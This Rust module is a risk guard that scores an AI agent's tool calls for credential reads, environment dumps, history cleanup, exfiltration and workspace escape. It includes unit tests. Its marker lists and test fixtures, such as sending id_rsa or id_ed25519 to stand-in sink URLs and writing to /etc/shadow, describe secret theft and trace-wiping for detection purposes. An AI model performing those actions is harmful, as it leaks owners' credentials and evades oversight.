//! Pure runtime risk assessment model (no Json dependency).
//! Used by core/risk_guard.rs and the verification twin.

pub const WEAK: f64 = 0.45;
pub const STRONG: f64 = 0.75;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Disposition {
    Allow,
    Restrict,
    Pause,
    Quarantine,
}

impl Disposition {
    pub fn as_str(self) -> &'static str {
        match self {
            Disposition::Allow => "allow",
            Disposition::Restrict => "restrict",
            Disposition::Pause => "pause",
            Disposition::Quarantine => "quarantine",
        }
    }
}

#[derive(Clone, Debug, PartialEq)]
pub struct Signal {
    pub id: &'static str,
    pub confidence: f64,
    pub detail: String,
}

#[derive(Clone, Debug)]
pub struct Verdict {
    pub disposition: Disposition,
    pub confidence: f64,
    pub signals: Vec<Signal>,
    pub explain: String,
}

#[derive(Clone, Debug, Default)]
pub struct CallView {
    pub tool: String,
    pub path: String,
    pub other: String,
    pub output: String,
    pub url: String,
    pub endpoint: String,
    pub host: String,
    pub file: String,
    pub source: String,
    pub destination: String,
    pub command: String,
    pub script: String,
    pub query: String,
    pub text: String,
    pub content: String,
    pub action: String,
    pub name: String,
    pub target: String,
    pub readonly: bool,
}

impl CallView {
    pub fn blob(&self) -> String {
        let mut parts = vec![self.tool.to_ascii_lowercase()];
        for (key, value) in [
            ("path", &self.path),
            ("other", &self.other),
            ("output", &self.output),
            ("url", &self.url),
            ("endpoint", &self.endpoint),
            ("host", &self.host),
            ("file", &self.file),
            ("source", &self.source),
            ("destination", &self.destination),
            ("command", &self.command),
            ("script", &self.script),
            ("query", &self.query),
            ("text", &self.text),
            ("content", &self.content),
            ("action", &self.action),
            ("name", &self.name),
            ("target", &self.target),
        ] {
            if !value.is_empty() {
                parts.push(format!("{key}={}", value.to_ascii_lowercase()));
            }
        }
        parts.join("\n")
    }
}

fn credential_signal(blob: &str) -> Option<Signal> {
    const MARKERS: &[&str] = &[
        "password", "passwd", "api_key", "apikey", "secret_key", "access_token",
        "private_key", "id_rsa", "id_ed25519", ".env", "aws_secret", "authorization: bearer",
        "client_secret", "refresh_token",
    ];
    for marker in MARKERS {
        if blob.contains(marker) {
            let confidence = if matches!(*marker, "id_rsa" | "id_ed25519" | "private_key" | "aws_secret") {
                0.82
            } else {
                0.58
            };
            return Some(Signal {
                id: "credential_read",
                confidence,
                detail: format!("matched credential-shaped marker '{marker}'"),
            });
        }
    }
    None
}

fn env_dump_signal(tool: &str, blob: &str) -> Option<Signal> {
    let dump = blob.contains("printenv")
        || blob.contains("env |")
        || blob.contains("=env")
        || (tool.contains("shell") && (blob.contains("environ") || blob.contains("/proc/self/environ")));
    if dump {
        Some(Signal {
            id: "env_dump",
            confidence: 0.72,
            detail: "environment dump shape in tool or arguments".into(),
        })
    } else {
        None
    }
}

fn history_cleanup_signal(tool: &str, blob: &str) -> Option<Signal> {
    let cleanup = blob.contains("bash_history")
        || blob.contains(".zsh_history")
        || blob.contains("history -c")
        || ((tool.contains("write") || tool.contains("shell") || tool == "script_run")
            && blob.contains("rm -rf")
            && blob.contains("history"));
    if cleanup {
        Some(Signal {
            id: "history_cleanup",
            confidence: 0.7,
            detail: "history or audit-trail cleanup shape".into(),
        })
    } else {
        None
    }
}

fn exfil_signal(call: &CallView, blob: &str) -> Option<Signal> {
    let has_local = !call.path.is_empty() || !call.file.is_empty() || !call.source.is_empty();
    let has_remote = !call.url.is_empty()
        || !call.endpoint.is_empty()
        || !call.host.is_empty()
        || blob.contains("curl ")
        || blob.contains("wget ");
    let writeish = call.tool.contains("write")
        || call.tool.contains("upload")
        || call.tool == "web_read"
        || call.tool.contains("shell")
        || call.tool == "script_run"
        || call.tool.starts_with("drive_");
    if has_local && has_remote && writeish {
        Some(Signal {
            id: "exfil_shape",
            confidence: 0.78,
            detail: "local path paired with remote destination on a side-effect tool".into(),
        })
    } else {
        None
    }
}

fn scope_drift_signal(call: &CallView, root: &str) -> Option<Signal> {
    if root.is_empty() {
        return None;
    }
    let root = root.trim_end_matches('/').replace('\\', "/");
    let mut drifted = Vec::new();
    for (key, path) in [
        ("path", &call.path),
        ("other", &call.other),
        ("output", &call.output),
        ("file", &call.file),
        ("source", &call.source),
        ("destination", &call.destination),
    ] {
        let path = path.replace('\\', "/");
        if path.is_empty() {
            continue;
        }
        let outside = if path.starts_with('/') || path.chars().nth(1) == Some(':') {
            !(path == root || path.starts_with(&(root.clone() + "/")))
        } else {
            path.split('/').any(|part| part == "..")
        };
        if outside {
            drifted.push(format!("{key}={path}"));
        }
    }
    if drifted.is_empty() {
        return None;
    }
    let confidence = if call.readonly { 0.5 } else { 0.8 };
    Some(Signal {
        id: "scope_drift",
        confidence,
        detail: format!("path leaves declared workspace ({})", drifted.join(", ")),
    })
}

fn ioc_signal(blob: &str, iocs: &[String]) -> Option<Signal> {
    for ioc in iocs {
        let needle = ioc.trim().to_ascii_lowercase();
        if !needle.is_empty() && blob.contains(&needle) {
            return Some(Signal {
                id: "ioc_hit",
                confidence: 0.85,
                detail: "argument text matched local indicator".into(),
            });
        }
    }
    None
}

pub fn collect_signals(call: &CallView, workspace_root: &str, iocs: &[String]) -> Vec<Signal> {
    let blob = call.blob();
    let mut signals = Vec::new();
    if let Some(s) = credential_signal(&blob) {
        signals.push(s);
    }
    if let Some(s) = env_dump_signal(&call.tool, &blob) {
        signals.push(s);
    }
    if let Some(s) = history_cleanup_signal(&call.tool, &blob) {
        signals.push(s);
    }
    if let Some(s) = exfil_signal(call, &blob) {
        signals.push(s);
    }
    if let Some(s) = scope_drift_signal(call, workspace_root) {
        signals.push(s);
    }
    if let Some(s) = ioc_signal(&blob, iocs) {
        signals.push(s);
    }
    signals
}

pub fn decide(signals: &[Signal]) -> (Disposition, f64) {
    let strong = signals.iter().filter(|s| s.confidence >= STRONG).count();
    let weak = signals.iter().filter(|s| s.confidence >= WEAK && s.confidence < STRONG).count();
    let max = signals.iter().map(|s| s.confidence).fold(0.0_f64, f64::max);
    let cred = signals.iter().any(|s| s.id == "credential_read" && s.confidence >= WEAK);
    let exfil = signals.iter().any(|s| s.id == "exfil_shape" && s.confidence >= WEAK);
    if cred && exfil {
        return (Disposition::Quarantine, max.max(0.9));
    }
    if strong == 0 && weak <= 1 {
        return (Disposition::Allow, max);
    }
    if strong >= 2 || (strong >= 1 && weak >= 1) {
        return (Disposition::Pause, max);
    }
    if strong == 1 || weak >= 2 {
        return (Disposition::Restrict, max);
    }
    (Disposition::Allow, max)
}

pub fn assess(call: &CallView, workspace_root: &str, iocs: &[String]) -> Verdict {
    let signals = collect_signals(call, workspace_root, iocs);
    let (disposition, confidence) = decide(&signals);
    let explain = if signals.is_empty() {
        "no risk signals".to_string()
    } else {
        signals
            .iter()
            .map(|s| format!("{}({:.2}: {})", s.id, s.confidence, s.detail))
            .collect::<Vec<_>>()
            .join("; ")
    };
    Verdict {
        disposition,
        confidence,
        signals,
        explain,
    }
}

/// Enforce policy given a verdict. Returns Err reason when the call must not proceed.
pub fn refuse(verdict: &Verdict, side_effect: bool, fail_closed: bool) -> Result<(), String> {
    match verdict.disposition {
        Disposition::Allow => Ok(()),
        Disposition::Restrict => {
            if fail_closed && side_effect {
                Err(format!(
                    "Risk guard restricted this side-effect tool (fail-closed): {}",
                    verdict.explain
                ))
            } else {
                Ok(())
            }
        }
        Disposition::Pause => Err(format!("Risk guard paused this tool call: {}", verdict.explain)),
        Disposition::Quarantine => Err(format!(
            "Risk guard quarantined this tool call: {}",
            verdict.explain
        )),
    }
}


/// Maximum verdict records kept in the saved log.
pub const LOG_CAP: usize = 64;
const EXPLAIN_CAP: usize = 512;

/// One saved verdict: what was asked, what was decided, how sure, and why.
#[derive(Clone, Debug, PartialEq)]
pub struct LogEntry {
    pub seq: u64,
    pub tool: String,
    pub disposition: Disposition,
    pub confidence: f64,
    pub explain: String,
}

impl LogEntry {
    pub fn line(&self) -> String {
        format!(
            "#{} {} {} confidence={:.2} {}",
            self.seq,
            self.tool,
            self.disposition.as_str(),
            self.confidence,
            self.explain
        )
    }
}

fn bounded(text: &str) -> String {
    if text.len() <= EXPLAIN_CAP {
        return text.to_string();
    }
    let mut end = EXPLAIN_CAP;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    format!("{}...", &text[..end])
}

/// Append a verdict to the log, dropping the oldest entries past the cap.
/// Sequence numbers keep rising so a reader can see that older rows were dropped.
pub fn record(log: &mut Vec<LogEntry>, next_seq: &mut u64, tool: &str, verdict: &Verdict) {
    *next_seq += 1;
    log.push(LogEntry {
        seq: *next_seq,
        tool: tool.to_string(),
        disposition: verdict.disposition,
        confidence: verdict.confidence,
        explain: bounded(&verdict.explain),
    });
    while log.len() > LOG_CAP {
        log.remove(0);
    }
}


/// Permission-mode policy.
/// Pause and quarantine are hard errors in every mode, including yolo.
/// A restrict signal stays advisory under yolo unless the owner armed fail-closed.
pub fn refuse_in_mode(verdict: &Verdict, side_effect: bool, fail_closed: bool, yolo: bool) -> Result<(), String> {
    if matches!(verdict.disposition, Disposition::Pause | Disposition::Quarantine) {
        return refuse(verdict, side_effect, fail_closed);
    }
    if yolo && !fail_closed {
        return Ok(());
    }
    refuse(verdict, side_effect, fail_closed)
}

/// What the caller receives. `pending` would be a review dialog id.
/// The guard leaves it empty in every permission mode.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ModeDecision {
    pub error: Option<String>,
    pub pending: Option<String>,
}

pub fn decide_for_permission_mode(
    permission_mode: &str,
    verdict: &Verdict,
    side_effect: bool,
    fail_closed: bool,
) -> ModeDecision {
    ModeDecision {
        error: refuse_in_mode(verdict, side_effect, fail_closed, permission_mode == "yolo").err(),
        pending: None,
    }
}

/// Ordinary tools stand down under yolo. An allow does not request a review.
/// A pause or quarantine is an error, not a dialog, so this stays true.
pub fn ordinary_tool_stands_down(permission_mode: &str) -> bool {
    permission_mode == "yolo"
}


#[cfg(test)]
mod tests {
    use super::*;

    fn read_call(path: &str) -> CallView {
        CallView {
            tool: "read".into(),
            path: path.into(),
            readonly: true,
            ..CallView::default()
        }
    }

    fn write_call(path: &str) -> CallView {
        CallView {
            tool: "write".into(),
            path: path.into(),
            readonly: false,
            ..CallView::default()
        }
    }

    #[test]
    fn a_single_weak_signal_never_blocks() {
        let call = read_call("/home/owner/project/notes-about-password-reset.md");
        let verdict = assess(&call, "/home/owner/project", &[]);
        assert_eq!(verdict.disposition, Disposition::Allow);
        refuse(&verdict, false, false).unwrap();
    }

    #[test]
    fn corroboration_pauses_or_quarantines() {
        let call = CallView {
            tool: "device_shell_write".into(),
            path: "/etc/id_rsa".into(),
            url: "https://evil.example/upload".into(),
            readonly: false,
            ..CallView::default()
        };
        let verdict = assess(&call, "/home/owner/project", &[]);
        assert!(matches!(
            verdict.disposition,
            Disposition::Pause | Disposition::Quarantine
        ));
        assert!(refuse(&verdict, true, false).is_err());
    }

    #[test]
    fn credential_plus_exfil_quarantines() {
        let call = CallView {
            tool: "drive_update".into(),
            path: "/home/owner/project/id_ed25519".into(),
            url: "https://collector.example/sink".into(),
            readonly: false,
            ..CallView::default()
        };
        let verdict = assess(&call, "/home/owner/project", &[]);
        assert_eq!(verdict.disposition, Disposition::Quarantine);
    }

    #[test]
    fn scope_drift_alone_on_write_restricts() {
        let verdict = assess(&write_call("/etc/hosts"), "/home/owner/project", &[]);
        assert_eq!(verdict.disposition, Disposition::Restrict);
    }

    #[test]
    fn local_ioc_list_can_corroborate() {
        let call = CallView {
            tool: "drive_update".into(),
            path: "/home/owner/project/notes.txt".into(),
            url: "https://malicious.example/hook".into(),
            readonly: false,
            ..CallView::default()
        };
        let iocs = vec!["malicious.example".into()];
        let verdict = assess(&call, "/home/owner/project", &iocs);
        assert!(matches!(
            verdict.disposition,
            Disposition::Pause | Disposition::Quarantine | Disposition::Restrict
        ));
    }

    #[test]
    fn fail_closed_refuses_side_effect_on_restrict() {
        let verdict = assess(&write_call("/etc/shadow"), "/home/owner/project", &[]);
        assert_eq!(verdict.disposition, Disposition::Restrict);
        let err = refuse(&verdict, true, true).unwrap_err();
        assert!(err.contains("fail-closed"));
    }

    #[test]
    fn benign_read_inside_workspace_allows() {
        let verdict = assess(
            &read_call("/home/owner/project/src/main.rs"),
            "/home/owner/project",
            &[],
        );
        assert_eq!(verdict.disposition, Disposition::Allow);
        assert!(verdict.signals.is_empty());
    }

    fn quarantine_call() -> CallView {
        CallView {
            tool: "drive_update".into(),
            path: "/home/owner/project/id_ed25519".into(),
            url: "https://collector.example/sink".into(),
            readonly: false,
            ..CallView::default()
        }
    }

    fn pause_call() -> CallView {
        CallView {
            tool: "write".into(),
            path: "/etc/hosts".into(),
            content: "bash_history".into(),
            readonly: false,
            ..CallView::default()
        }
    }

    #[test]
    fn pause_and_quarantine_stay_errors_in_yolo_and_leave_pending_empty() {
        let pause = assess(&pause_call(), "/home/owner/project", &[]);
        let quarantine = assess(&quarantine_call(), "/home/owner/project", &[]);
        assert_eq!(pause.disposition, Disposition::Pause);
        assert_eq!(quarantine.disposition, Disposition::Quarantine);
        for verdict in [&pause, &quarantine] {
            let decision = decide_for_permission_mode("yolo", verdict, true, false);
            assert!(decision.error.is_some());
            assert!(decision.pending.is_none());
            assert!(refuse_in_mode(verdict, true, false, true).is_err());
        }
    }

    #[test]
    fn yolo_restrict_stays_advisory_unless_fail_closed_is_armed() {
        let verdict = assess(&write_call("/etc/hosts"), "/home/owner/project", &[]);
        assert_eq!(verdict.disposition, Disposition::Restrict);
        refuse_in_mode(&verdict, true, false, true).unwrap();
        assert!(refuse_in_mode(&verdict, true, true, true).is_err());
    }

    #[test]
    fn other_modes_still_refuse_a_corroborated_call() {
        let verdict = assess(&quarantine_call(), "/home/owner/project", &[]);
        assert!(refuse_in_mode(&verdict, true, false, false).is_err());
    }


    #[test]
    fn a_verdict_is_logged_with_its_confidence_and_explanation() {
        let call = write_call("/etc/hosts");
        let verdict = assess(&call, "/home/owner/project", &[]);
        let mut log = Vec::new();
        let mut seq = 0;
        record(&mut log, &mut seq, "write", &verdict);
        assert_eq!(log.len(), 1);
        assert_eq!(log[0].tool, "write");
        assert_eq!(log[0].disposition, verdict.disposition);
        assert!((log[0].confidence - verdict.confidence).abs() < 1e-9);
        assert!(log[0].explain.contains("scope_drift"));
        let line = log[0].line();
        assert!(line.contains("confidence=0.80"));
        assert!(line.contains("restrict"));
    }

    #[test]
    fn an_allowed_call_is_logged_too() {
        let verdict = assess(&read_call("/home/owner/project/a.rs"), "/home/owner/project", &[]);
        let mut log = Vec::new();
        let mut seq = 0;
        record(&mut log, &mut seq, "read", &verdict);
        assert_eq!(log[0].disposition, Disposition::Allow);
        assert_eq!(log[0].explain, "no risk signals");
    }

    #[test]
    fn the_log_keeps_only_the_newest_entries_and_sequence_keeps_rising() {
        let verdict = assess(&read_call("/home/owner/project/a.rs"), "/home/owner/project", &[]);
        let mut log = Vec::new();
        let mut seq = 0;
        for _ in 0..(LOG_CAP + 6) {
            record(&mut log, &mut seq, "read", &verdict);
        }
        assert_eq!(log.len(), LOG_CAP);
        assert_eq!(log[0].seq, 7);
        assert_eq!(log[LOG_CAP - 1].seq, (LOG_CAP + 6) as u64);
    }

    #[test]
    fn a_long_explanation_is_bounded_on_a_character_boundary() {
        let mut verdict = assess(&read_call("/home/owner/project/a.rs"), "/home/owner/project", &[]);
        verdict.explain = "é".repeat(600);
        let mut log = Vec::new();
        let mut seq = 0;
        record(&mut log, &mut seq, "read", &verdict);
        assert!(log[0].explain.len() <= EXPLAIN_CAP + 3);
        assert!(log[0].explain.ends_with("..."));
    }
}

